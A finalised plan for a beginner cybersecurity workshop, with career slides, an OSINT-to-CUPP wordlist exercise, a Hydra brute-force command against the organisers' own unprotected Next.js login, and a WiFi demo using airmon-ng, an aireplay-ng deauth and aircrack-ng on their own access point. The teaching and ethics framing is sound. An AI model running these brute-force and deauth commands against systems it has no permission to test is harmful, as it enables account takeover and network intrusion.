# 🛡️ Cybersecurity Beginner Awareness Session — FINAL PLAN

**Goal:** Get complete beginners excited about cybersecurity through hands-on, story-driven challenges — brute-force login, WiFi hacking demo, and prevention — ending with a pitch to join the field.

**Duration:** 2 hours (locked)

**Status:** 🟢 Locked — all decisions finalized. Ready for pre-event prep.

---

## ⚠️ Ground Rules (Non-Negotiable)

- We only attack **infrastructure we own and control** (our own web app, our own router).
- Ethics/legal disclaimer is delivered as its own block before any hands-on activity.
- OSINT is done on a **fake persona we build ourselves**, not real people or real third-party accounts.
- WiFi demo uses **our own dedicated AP**, never the venue's network.

---

## 🕐 Final Session Timeline (2 Hours)

| Time | Segment | Length |
|------|---------|--------|
| 0–38 min | Cybersecurity awareness presentation | 38 min |
| 38–40 min | Ethics & legal disclaimer | 2 min |
| 40–60 min | OSINT challenge + wordlist generation | 20 min |
| 60–85 min | Brute-force the login page (hands-on) | 25 min |
| 85–105 min | Live WiFi hacking demo | 20 min |
| 105–115 min | Prevention & defense walkthrough | 10 min |
| 115–120 min | Closing pitch + concrete CTA | 5 min |

---

## ✅ Locked Decisions Reference

| # | Decision | Locked Choice |
|---|----------|----------------|
| 1 | Session length | 2 hrs total; presentation replaces intro, other segments compressed |
| 2 | Target login site | Custom Next.js app (login page + success/flag page) |
| 3 | Hosting | **EC2 instance (2GB RAM, e.g. t3.small)** — see reasoning below |
| 4 | OSINT hunt style | Semi open-ended — username given as hint, participants use Sherlock + manual browsing |
| 5 | Wordlist tool | CUPP (primary) |
| 6 | Brute-force tool | Hydra (primary) |
| 7 | WiFi demo environment | Kali VM (primary) + Live USB boot (backup). No pre-recorded video fallback. |
| 8 | Closing CTA | Concrete CTA — end with a specific next step (club signup / next CTF) |

**Hosting reasoning (Vercel vs EC2, 2GB RAM, ~50 brute-force attempts):** At 50 attempts, compute load is trivial on either platform — this isn't a capacity decision. It's a control decision. Vercel's built-in bot/abuse protection is designed to catch exactly the traffic pattern Hydra generates (rapid repeated failed-login POSTs) and could silently throttle or block the demo live, in front of the audience. EC2 gives full control: no third-party WAF, no surprise rate-limiting you didn't configure yourself, predictable behavior. Lock the EC2 security group to the venue's IP range for the session and tear the instance down immediately after — it's a deliberately vulnerable app.

---

# Part 0: Cybersecurity Awareness Presentation (0–38 min)

**Format:** minimum viable slide count for ~38 min live delivery — dense, presenter-narrated slides rather than one-idea-per-slide. Timings below are targets; rehearse once to confirm pacing.

### Slide 1 — Title (1 min)
**Welcome to Cybersecurity 101**
*Breaking In, Defending, and Where You Fit*

### Slide 2 — What Is Cybersecurity? (2 min)
- The practice of protecting systems, networks, and data from unauthorized access, damage, or disruption
- Core goal — protect the **CIA Triad**:
  - **Confidentiality** — only the right people can see it
  - **Integrity** — data isn't tampered with
  - **Availability** — systems stay up when they're needed
- It's not just "hackers in hoodies" — it's a huge, structured profession with many career paths

### Slide 3 — Why It Matters (2 min)
- Every business, government, and person now runs on connected systems
- A single breach can cost millions and expose the personal data of millions of people
- Attackers only need to find **one** weakness; defenders have to cover **all** of them
- That asymmetry is exactly why this field is growing so fast, and why it needs more people

### Slide 4 — The Cybersecurity Ecosystem, Part 1 (2.5 min)
- **Network Security** — protecting the infrastructure data travels through
- **Application Security (AppSec)** — securing the software itself, in the code
- **Cloud Security** — securing AWS/Azure/GCP environments
- **Endpoint Security** — protecting laptops, phones, servers — the devices themselves

### Slide 5 — The Cybersecurity Ecosystem, Part 2 (2.5 min)
- **Offensive Security** (Red Team / Pentesting) — legally attacking to find holes first
- **Defensive Security** (Blue Team / SOC) — monitoring and stopping live attacks
- **GRC** (Governance, Risk & Compliance) — policy, law, and risk management
- **DFIR** (Digital Forensics & Incident Response) — investigating after a breach
- *Also worth knowing: Cryptography, Threat Intelligence, IoT/OT Security*

### Slide 6 — Roles: Offensive (3 min)
- **Penetration Tester / Ethical Hacker** — hired to legally break into systems and report the holes before real attackers find them
- **Red Teamer** — simulates a real adversary attacking an organization end-to-end (people, process, tech), often without staff knowing when
- **Bug Bounty Hunter** — independently finds and reports vulnerabilities in companies' public bounty programs for payouts

### Slide 7 — Roles: Defensive (3 min)
- **SOC Analyst** — watches security alerts in real time and decides what's a real threat
- **Incident Responder / DFIR Specialist** — investigates what happened after a breach: how, when, what was taken
- **Threat Hunter** — proactively looks for attackers already inside a network before automated tools catch them

### Slide 8 — Roles: Building & Engineering (3 min)
- **Security Engineer** — designs and builds security infrastructure (firewalls, monitoring, IAM)
- **AppSec Engineer** — works with developers to find and fix vulnerabilities in code before it ships
- **Cloud Security Engineer** — secures cloud environments; one of the fastest-growing specialties right now

### Slide 9 — Roles: Governance & Leadership (2.5 min)
- **GRC Analyst** — makes sure the organization follows security laws, regulations, and internal policy
- **Security Consultant** — advises multiple organizations on their security posture and strategy
- **CISO** (Chief Information Security Officer) — senior leader who owns security strategy and risk for the whole organization

### Slide 10 — How Cybersecurity Links to Other Fields (3 min)

| Field | How It Connects | Key Difference |
|---|---|---|
| Software Engineering | Same code, same systems — secure coding is a security skill | SE optimizes for building features; security thinks about how those features get abused |
| Data Science / ML | Powers malware detection, anomaly detection, SIEM correlation | Data science optimizes for accuracy on data; security also has to out-think an adversary trying to fool the model |
| IT / Networking | Same infrastructure — servers, routers, networks | IT focuses on keeping systems running; security focuses on keeping them from being misused |

### Slide 11 — What Can You Actually Do, Starting Today? (2.5 min)
- Build a home lab — a couple of VMs is enough to start
- Try Capture The Flag (CTF) challenges — no experience needed
- Go for an entry certification (e.g. CompTIA Security+) once you know the basics
- Read other players' CTF writeups — you learn fast by seeing how someone else solved it
- Join a community — local club, Discord servers, CTF teams

### Slide 12 — What Is a CTF? (2 min)
- **Capture The Flag** — a gamified security challenge where you find a hidden "flag" (a secret string) by exploiting a deliberately vulnerable system
- Two common formats:
  - **Jeopardy-style** — independent challenges across categories, solve any in any order
  - **Attack-Defense** — teams attack opponents and defend their own systems live
- It's literally what we're doing in the next hour — legal, safe, hands-on hacking practice

### Slide 13 — CTF Categories (2.5 min)
- **Web** — exploit vulnerabilities in websites/web apps *(what we're doing today)*
- **Crypto** — break weak or misused encryption
- **Pwn / Binary Exploitation** — exploit vulnerable compiled programs
- **Forensics** — recover hidden info from files, memory dumps, network captures
- **OSINT** — find information about a target using only public sources *(also what we're doing today)*
- **Reverse Engineering** — figure out what a compiled program does without its source code
- **Misc** — puzzles, scripting, odd formats — everything else

### Slide 14 — Platforms to Practice (2.5 min)
- **TryHackMe** — best for total beginners, guided rooms
- **HackTheBox** — more independent, huge range of difficulty
- **PicoCTF** — built for students, runs a yearly beginner-friendly competition
- **OverTheWire** — classic Linux/security "wargames"
- **PortSwigger Web Security Academy** — free, deep dive specifically into web vulnerabilities
- **CTFtime.org** — calendar of live competitions worldwide, plus team rankings

### Slide 15 — Today's Roadmap (2 min)
- We're about to do three real things: find info about a fake target (OSINT), turn that into a smart password list, and use it to break into a login page
- Then we'll do a live WiFi password crack
- Then we'll flip it around and show you exactly how to defend against everything you just saw
- Everything runs on infrastructure we built and own — never anything or anyone else's

### Slide 16 — Ethics & Legal Ground Rules (38–40 min, 2 min, mandatory)
- Everything today happens on systems we built and own — our login app, our WiFi router
- The OSINT target is a fake persona we created — not a real person
- Unauthorized access to systems you don't own or have permission to test is illegal in virtually every country. What you learn today is for defense and *authorized* testing only
- Using these skills outside a lab like this without written permission is a crime, not a CTF

---

# Part 1: OSINT + Wordlist + Brute-Force (40–85 min)

### Pre-Event Setup (do this in advance, not live)

1. **Build the persona safely.** Self-host simple static mockup "profile" pages (basic HTML styled like social profiles) for the pet name / birth year / favorite team / city reveal, rather than creating fake accounts on real platforms — real-platform fake/impersonation accounts risk violating those platforms' Terms of Service and aren't reliable to depend on for a timed live event.
2. **Demo Sherlock separately.** Show Sherlock live against one of the organizers' own legitimate, existing handles as a tool demonstration ("here's what this tool does"), then have participants do the actual detail-gathering against the self-hosted mock profile pages. This keeps the Sherlock demo honest to its real purpose without depending on fake accounts existing on real platforms.
3. **Provision the EC2 target.** t3.small (2GB RAM), Ubuntu, security group locked to the venue's IP range only.
4. **Deploy the Next.js app.** Login page + a "flag" success page. Node + pm2 (or `next start`) behind the instance's public IP or a throwaway domain.
5. **Critical technical detail:** build the login API route to accept a standard `application/x-www-form-urlencoded` POST body (not JSON). Hydra's `http-post-form` module expects form-encoded fields — a JSON API route will make Hydra's default syntax fail and cost you debugging time live.
6. **Seed the credentials.** Set the target account's password to something CUPP will plausibly generate from the persona details (e.g. `pet name + birth year`), and confirm it end-to-end before the event: run the full pipeline yourself (OSINT hint → CUPP → Hydra) and time it.
7. **Deliberately leave off rate limiting/lockout/CAPTCHA** on this instance — that absence is the teaching point for Part 3. Take the instance down right after the session.

### Live Steps — OSINT + Wordlist (40–60 min, 20 min)

| Time | Step |
|---|---|
| 40:00–40:02 | Reveal the target username to participants |
| 40:02–40:12 | Participants browse the self-hosted mock profile pages, noting pet name, birth year, favorite team, city, etc. |
| 40:12–40:20 | Guided group run of CUPP with the gathered details to generate `wordlist.txt` |
| 40:20–40:22 | Buffer / transition |

```bash
git clone https://github.com/Mebus/cupp.git
cd cupp && python3 cupp.py -i
```

### Live Steps — Brute-Force (60–85 min, 25 min)

| Time | Step |
|---|---|
| 60:00–60:05 | Explain Hydra syntax and point at the EC2 target together as a group |
| 60:05–60:20 | Participants run Hydra against the target with their generated wordlist |
| 60:20–60:23 | First successful logins hit the celebratory "flag" page |
| 60:23–60:25 | Quick recap of what just happened technically |

```bash
hydra -l alex_wanders92 -P wordlist.txt <ec2-public-ip> https-post-form \
"/api/login:username=^USER^&password=^PASS^:Invalid credentials" -s 443
```

---

# Part 2: Live WiFi Hacking Demo (85–105 min, 20 min)

### Environment
- **Primary:** Kali VM (VMware/VirtualBox) with USB WiFi adapter passthrough (adapter supporting monitor mode + packet injection, e.g. Alfa AWUS036ACH/NHA)
- **Backup:** Live Kali USB boot on the demo laptop if VM/passthrough has issues on the day
- No pre-recorded fallback — both environments should be tested on the actual demo laptop and adapter *before* the event

### Pre-Staging (to fit the compressed 20-min slot)
- Know the dedicated AP's BSSID and channel in advance — don't rely on live scanning to find it
- Seed the demo WiFi password near the top of the wordlist used for cracking, so `aircrack-ng` completes quickly and predictably rather than taking an unpredictable amount of time live

### Tools
```bash
sudo apt install aircrack-ng
```

### Step-by-Step

| Time | Step | Command |
|---|---|---|
| 85–88 | Monitor mode | `sudo airmon-ng start wlan0` |
| 88–90 | Confirm target (BSSID/channel pre-known) | `sudo airodump-ng -c <channel> --bssid <BSSID> -w capture wlan0mon` |
| 90–95 | Force a handshake (deauth) | `sudo aireplay-ng -0 5 -a <BSSID> wlan0mon` |
| 95–103 | Crack the handshake | `aircrack-ng -w wordlist.txt -b <BSSID> capture-01.cap` |
| 103–105 | Recap: Monitor → Capture → Force Handshake → Crack | — |

---

# Part 3: Prevention & Defense (105–115 min, 10 min)

**Frame:** "For every attack we just did, here's the defense."

### Against Brute-Force Login Attacks (3 min)
- Rate limiting / account lockout after X failed attempts
- CAPTCHA after repeated failures
- Multi-Factor Authentication (MFA)
- Strong, unique passwords not derived from public info

### Against OSINT-Based Attacks (3 min)
- Audit what's public on personal social profiles
- Avoid personally-identifiable info in passwords/security questions
- Use a password manager for random, unrelated passwords

### Against WiFi Cracking (4 min)
- Use WPA3 where possible
- Long, random WiFi passwords (16+ characters)
- Disable WPS
- Consider 802.1X/Enterprise WiFi for organizations

---

# Part 4: Closing Pitch + Concrete CTA (115–120 min, 5 min)

> *"Everything you saw today — breaking in, cracking passwords, capturing WiFi — took maybe 20 lines of commands. Now imagine being the person who builds the tools that stop this, finds these holes before attackers do, or investigates when it happens anyway. That's cybersecurity. If today felt exciting, this field has room for you."*

**Concrete CTA (fill in before the event):**
- "Scan this QR code / go to `[FILL IN: signup link]` to join `[FILL IN: club name]`"
- Or: "Our next CTF is on `[FILL IN: date]` — sign up right now while it's fresh"
- Display the QR code/link on screen during this slide and collect sign-ups live, while excitement is highest

---

# ✅ Pre-Event Checklist

- [ ] EC2 instance provisioned, Next.js app deployed, form-encoded login route confirmed working with Hydra syntax
- [ ] Full pipeline timed end-to-end: OSINT hint → mock profiles → CUPP → Hydra crack
- [ ] Security group locked to venue IP range; plan to tear the instance down immediately post-event
- [ ] Self-hosted mock OSINT profile pages built and tested
- [ ] Kali VM *and* live USB boot both tested on the actual demo laptop + WiFi adapter beforehand
- [ ] Dedicated AP's BSSID/channel known in advance; demo password seeded near the top of the crack wordlist
- [ ] Full run-through rehearsed once at real timing to confirm the compressed 2-hour schedule holds
- [ ] Closing CTA (signup link/QR code, club or CTF details) finalized and ready to display

---

*Final plan — all decisions locked. Ready to move into pre-event prep and rehearsal.*
